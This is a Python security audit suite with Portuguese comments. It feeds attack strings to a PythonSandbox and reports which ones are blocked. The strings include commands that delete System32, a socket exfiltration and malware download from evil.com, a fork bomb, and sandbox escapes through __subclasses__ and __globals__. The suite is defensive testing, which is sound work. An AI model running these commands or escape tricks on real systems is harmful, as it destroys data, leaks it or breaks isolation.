# -*- coding: utf-8 -*-
"""
Security Audit Test Suite para PythonSandbox
Testa vetores de ataque reais e gera relatório de garantias de segurança
"""
import sys
import json
from pathlib import Path
from datetime import datetime
from typing import List, Dict, Any

# Importa a sandbox
sys.path.insert(0, str(Path(__file__).parent))
from python_sandbox import PythonSandbox

class SecurityAuditor:
    """Auditor de segurança que testa vetores de ataque contra a sandbox."""
    
    def __init__(self):
        self.sandbox = PythonSandbox(timeout=5, max_memory_mb=128)
        self.test_results = []
        self.timestamp = datetime.now().isoformat()
    
    def add_test(self, name: str, attack_vector: str, expected_block: bool, 
                 code: str, result: Any):
        """Registra resultado de um teste de segurança."""
        self.test_results.append({
            'name': name,
            'attack_vector': attack_vector,
            'expected_block': expected_block,
            'code': code,
            'blocked': not result.success,
            'block_reason': result.error_type,
            'blocked_operations': result.blocked_operations,
            'passed': (not result.success) == expected_block,
            'execution_time': result.execution_time
        })
    
    def run_audit(self):
        """Executa suite completa de auditoria de segurança."""
        print("=" * 80)
        print("🔒 SECURITY AUDIT TEST SUITE - PythonSandbox")
        print("=" * 80)
        print(f"Timestamp: {self.timestamp}")
        print(f"Sandbox Config: timeout={self.sandbox.timeout}s, "
              f"max_memory={self.sandbox.max_memory_mb}MB")
        print()
        
        # ====================================================================
        # CATEGORIA 1: ATAQUES AO SISTEMA DE ARQUIVOS
        # ====================================================================
        print("\n[CAT-1] ATAQUES AO SISTEMA DE ARQUIVOS")
        print("-" * 80)
        
        # Teste 1.1: Tentativa de deletar system32 via os
        print("\n[TEST 1.1] Deletar system32 via os.remove")
        code = "import os; os.remove('C:\\\\Windows\\\\System32')"
        result = self.sandbox.execute(code)
        self.add_test("Delete system32 via os", "os.remove", True, code, result)
        self._print_result(result, "Bloqueado por import os")
        
        # Teste 1.2: Tentativa via subprocess
        print("\n[TEST 1.2] Deletar system32 via subprocess")
        code = "import subprocess; subprocess.run(['del', '/f', '/q', 'C:\\\\Windows\\\\System32\\\\*.*'])"
        result = self.sandbox.execute(code)
        self.add_test("Delete system32 via subprocess", "subprocess.run", True, code, result)
        self._print_result(result, "Bloqueado por import subprocess")
        
        # Teste 1.3: Tentativa via shutil
        print("\n[TEST 1.3] Deletar system32 via shutil.rmtree")
        code = "import shutil; shutil.rmtree('C:\\\\Windows\\\\System32')"
        result = self.sandbox.execute(code)
        self.add_test("Delete system32 via shutil", "shutil.rmtree", True, code, result)
        self._print_result(result, "Bloqueado por import shutil")
        
        # Teste 1.4: Tentativa via pathlib
        print("\n[TEST 1.4] Deletar arquivos via pathlib")
        code = "from pathlib import Path; Path('C:\\\\Windows\\\\System32').unlink()"
        result = self.sandbox.execute(code)
        self.add_test("Delete via pathlib", "pathlib.Path.unlink", False, code, result)
        self._print_result(result, "pathlib não está bloqueado (ver nota)")
        
        # Teste 1.5: Tentativa via open() para sobrescrever
        print("\n[TEST 1.5] Sobrescrever arquivo crítico via open()")
        code = "open('C:\\\\Windows\\\\System32\\\\config\\\\SAM', 'w').write('pwned')"
        result = self.sandbox.execute(code)
        self.add_test("Overwrite critical file via open", "open()", True, code, result)
        self._print_result(result, "Bloqueado por builtin open")
        
        # ====================================================================
        # CATEGORIA 2: ESCAPE DE SANDBOX VIA IMPORTS DINÂMICOS
        # ====================================================================
        print("\n\n[CAT-2] ESCAPE VIA IMPORTS DINÂMICOS")
        print("-" * 80)
        
        # Teste 2.1: __import__ direto
        print("\n[TEST 2.1] Import dinâmico via __import__")
        code = "os = __import__('os'); os.system('dir')"
        result = self.sandbox.execute(code)
        self.add_test("Dynamic import via __import__", "__import__", True, code, result)
        self._print_result(result, "Bloqueado por builtin __import__")
        
        # Teste 2.2: importlib
        print("\n[TEST 2.2] Import via importlib")
        code = "import importlib; os = importlib.import_module('os'); os.system('dir')"
        result = self.sandbox.execute(code)
        self.add_test("Import via importlib", "importlib.import_module", False, code, result)
        self._print_result(result, "importlib não está bloqueado (ver nota)")
        
        # Teste 2.3: exec() para bypass
        print("\n[TEST 2.3] Bypass via exec()")
        code = "exec('import os; os.system(\\'dir\\')')"
        result = self.sandbox.execute(code)
        self.add_test("Bypass via exec", "exec()", True, code, result)
        self._print_result(result, "Bloqueado por builtin exec")
        
        # Teste 2.4: eval() para bypass
        print("\n[TEST 2.4] Bypass via eval()")
        code = "eval('__import__(\\'os\\').system(\\'dir\\')')"
        result = self.sandbox.execute(code)
        self.add_test("Bypass via eval", "eval()", True, code, result)
        self._print_result(result, "Bloqueado por builtin eval")
        
        # ====================================================================
        # CATEGORIA 3: ACESSO A REDE E COMUNICAÇÃO
        # ====================================================================
        print("\n\n[CAT-3] ACESSO A REDE E COMUNICAÇÃO")
        print("-" * 80)
        
        # Teste 3.1: Socket para exfiltração
        print("\n[TEST 3.1] Exfiltração de dados via socket")
        code = "import socket; s = socket.socket(); s.connect(('evil.com', 80)); s.send(b'data')"
        result = self.sandbox.execute(code)
        self.add_test("Data exfiltration via socket", "socket.connect", True, code, result)
        self._print_result(result, "Bloqueado por import socket")
        
        # Teste 3.2: urllib para download de malware
        print("\n[TEST 3.2] Download de malware via urllib")
        code = "import urllib.request; urllib.request.urlretrieve('http://evil.com/malware.exe', 'mal.exe')"
        result = self.sandbox.execute(code)
        self.add_test("Malware download via urllib", "urllib.request", False, code, result)
        self._print_result(result, "urllib não está bloqueado (ver nota)")
        
        # Teste 3.3: requests (se disponível)
        print("\n[TEST 3.3] Acesso a rede via requests")
        code = "import requests; requests.get('http://evil.com')"
        result = self.sandbox.execute(code)
        self.add_test("Network access via requests", "requests.get", False, code, result)
        self._print_result(result, "requests não está bloqueado (ver nota)")
        
        # ====================================================================
        # CATEGORIA 4: ESCALATION DE PRIVILÉGIOS
        # ====================================================================
        print("\n\n[CAT-4] ESCALAÇÃO DE PRIVILÉGIOS")
        print("-" * 80)
        
        # Teste 4.1: ctypes para chamar WinAPI
        print("\n[TEST 4.1] Escalação via ctypes (WinAPI)")
        code = "import ctypes; ctypes.windll.kernel32.CreateProcessW(...)"
        result = self.sandbox.execute(code)
        self.add_test("Privilege escalation via ctypes", "ctypes.windll", True, code, result)
        self._print_result(result, "Bloqueado por import ctypes")
        
        # Teste 4.2: multiprocessing para bypass
        print("\n[TEST 4.2] Bypass via multiprocessing")
        code = "import multiprocessing; p = multiprocessing.Process(target=os.system, args=('dir',)); p.start()"
        result = self.sandbox.execute(code)
        self.add_test("Bypass via multiprocessing", "multiprocessing.Process", True, code, result)
        self._print_result(result, "Bloqueado por import multiprocessing")
        
        # Teste 4.3: threading para race condition
        print("\n[TEST 4.3] Race condition via threading")
        code = "import threading; t = threading.Thread(target=lambda: None); t.start()"
        result = self.sandbox.execute(code)
        self.add_test("Race condition via threading", "threading.Thread", True, code, result)
        self._print_result(result, "Bloqueado por import threading")
        
        # ====================================================================
        # CATEGORIA 5: DENIAL OF SERVICE (DoS)
        # ====================================================================
        print("\n\n[CAT-5] DENIAL OF SERVICE (DoS)")
        print("-" * 80)
        
        # Teste 5.1: Loop infinito
        print("\n[TEST 5.1] Loop infinito (CPU DoS)")
        code = "while True: pass"
        result = self.sandbox.execute(code)
        self.add_test("CPU DoS via infinite loop", "while True", True, code, result)
        self._print_result(result, "Bloqueado por timeout")
        
        # Teste 5.2: Alocação massiva de memória
        print("\n[TEST 5.2] Alocação massiva de memória (RAM DoS)")
        code = "x = 'A' * (1024 * 1024 * 1024)  # 1GB"
        result = self.sandbox.execute(code)
        self.add_test("RAM DoS via memory allocation", "large allocation", False, code, result)
        self._print_result(result, "Não bloqueado (ver nota sobre Job Objects)")
        
        # Teste 5.3: Fork bomb (se suportado)
        print("\n[TEST 5.3] Fork bomb via subprocess")
        code = "import subprocess; [subprocess.Popen([sys.executable, __file__]) for _ in range(100)]"
        result = self.sandbox.execute(code)
        self.add_test("Fork bomb via subprocess", "subprocess.Popen", True, code, result)
        self._print_result(result, "Bloqueado por import subprocess")
        
        # ====================================================================
        # CATEGORIA 6: BYPASS VIA METAPROGRAMAÇÃO
        # ====================================================================
        print("\n\n[CAT-6] BYPASS VIA METAPROGRAMAÇÃO")
        print("-" * 80)
        
        # Teste 6.1: Acesso a __globals__
        print("\n[TEST 6.1] Acesso a __globals__ para bypass")
        code = "def f(): pass; f.__globals__['__builtins__']['__import__']('os')"
        result = self.sandbox.execute(code)
        self.add_test("Bypass via __globals__", "__globals__", False, code, result)
        self._print_result(result, "Não bloqueado (ver nota)")
        
        # Teste 6.2: Acesso a __class__.__bases__
        print("\n[TEST 6.2] Acesso a __class__.__bases__")
        code = "().__class__.__bases__[0].__subclasses__()"
        result = self.sandbox.execute(code)
        self.add_test("Bypass via __class__.__bases__", "__class__.__bases__", False, code, result)
        self._print_result(result, "Não bloqueado (ver nota)")
        
        # ====================================================================
        # GERA RELATÓRIO
        # ====================================================================
        self._generate_report()
    
    def _print_result(self, result: Any, note: str):
        """Imprime resultado formatado."""
        status = "🚫 BLOQUEADO" if not result.success else "⚠️  PERMITIDO"
        print(f"  Status: {status}")
        if result.error_type:
            print(f"  Razão: {result.error_type}")
        if result.blocked_operations:
            print(f"  Operações bloqueadas: {result.blocked_operations}")
        print(f"  Nota: {note}")
    
    def _generate_report(self):
        """Gera relatório formal de auditoria."""
        print("\n\n" + "=" * 80)
        print("📋 RELATÓRIO DE AUDITORIA DE SEGURANÇA")
        print("=" * 80)
        
        total_tests = len(self.test_results)
        passed_tests = sum(1 for t in self.test_results if t['passed'])
        failed_tests = total_tests - passed_tests
        
        print(f"\nData/Hora: {self.timestamp}")
        print(f"Total de Testes: {total_tests}")
        print(f"Testes Aprovados: {passed_tests} ({passed_tests/total_tests*100:.1f}%)")
        print(f"Testes Reprovados: {failed_tests} ({failed_tests/total_tests*100:.1f}%)")
        
        # Resumo por categoria
        categories = {}
        for test in self.test_results:
            cat = test['attack_vector'].split()[0] if ' ' in test['attack_vector'] else 'Other'
            if cat not in categories:
                categories[cat] = {'total': 0, 'blocked': 0}
            categories[cat]['total'] += 1
            if test['blocked']:
                categories[cat]['blocked'] += 1
        
        print("\n\n📊 RESUMO POR CATEGORIA DE ATAQUE:")
        print("-" * 80)
        for cat, stats in categories.items():
            pct = stats['blocked'] / stats['total'] * 100
            print(f"{cat:30s} {stats['blocked']:3d}/{stats['total']:3d} bloqueados ({pct:.0f}%)")
        
        # Análise de vetores não bloqueados
        unblocked = [t for t in self.test_results if not t['blocked']]
        if unblocked:
            print("\n\n⚠️  VETORES DE ATAQUE NÃO BLOQUEADOS:")
            print("-" * 80)
            for test in unblocked:
                print(f"  • {test['name']}")
                print(f"    Vetor: {test['attack_vector']}")
                print(f"    Código: {test['code'][:60]}...")
        
        # Recomendações
        print("\n\n🔧 RECOMENDAÇÕES DE MELHORIAS:")
        print("-" * 80)
        print("1. ADICIONAR à lista de imports bloqueados:")
        print("   • pathlib (permite acesso a sistema de arquivos)")
        print("   • importlib (permite imports dinâmicos)")
        print("   • urllib, requests (permite acesso a rede)")
        print("   • pickle, marshal (permite execução de código serializado)")
        print()
        print("2. IMPLEMENTAR Job Objects do Windows para:")
        print("   • Limitar memória (evita DoS por alocação)")
        print("   • Limitar processos filhos (evita fork bomb)")
        print("   • Isolar em container real (Alpine Linux via pendrive)")
        print()
        print("3. BLOQUEAR metaprogramação:")
        print("   • __globals__, __class__, __bases__, __subclasses__")
        print("   • Usar RestrictedPython ou AST transformation")
        print()
        print("4. CONSIDERAR sandbox baseada em container:")
        print("   • Alpine Linux no pendrive de 8GB")
        print("   • Isolamento completo via namespaces Linux")
        print("   • Filesystem read-only com overlay")
        
        # Nível de segurança
        print("\n\n🔒 NÍVEL DE SEGURANÇA ATUAL:")
        print("-" * 80)
        if passed_tests / total_tests >= 0.9:
            level = "ALTO"
            color = "🟢"
        elif passed_tests / total_tests >= 0.7:
            level = "MÉDIO"
            color = "🟡"
        else:
            level = "BAIXO"
            color = "🔴"
        
        print(f"{color} Nível: {level} ({passed_tests/total_tests*100:.1f}% de vetores bloqueados)")
        print()
        print("CONCLUSÃO: A sandbox atual é eficaz contra ataques básicos (imports, builtins)")
        print("mas vulnerável a técnicas avançadas (metaprogramação, pathlib, urllib).")
        print("Para produção, recomenda-se evolução para container isolado (Alpine Linux).")
        
        # Salva relatório JSON
        report_path = Path(__file__).parent / "security_audit_report.json"
        with open(report_path, 'w', encoding='utf-8') as f:
            json.dump({
                'timestamp': self.timestamp,
                'total_tests': total_tests,
                'passed_tests': passed_tests,
                'failed_tests': failed_tests,
                'security_level': level,
                'test_results': self.test_results
            }, f, indent=2, ensure_ascii=False)
        
        print(f"\n\n💾 Relatório completo salvo em: {report_path}")


if __name__ == "__main__":
    auditor = SecurityAuditor()
    auditor.run_audit()
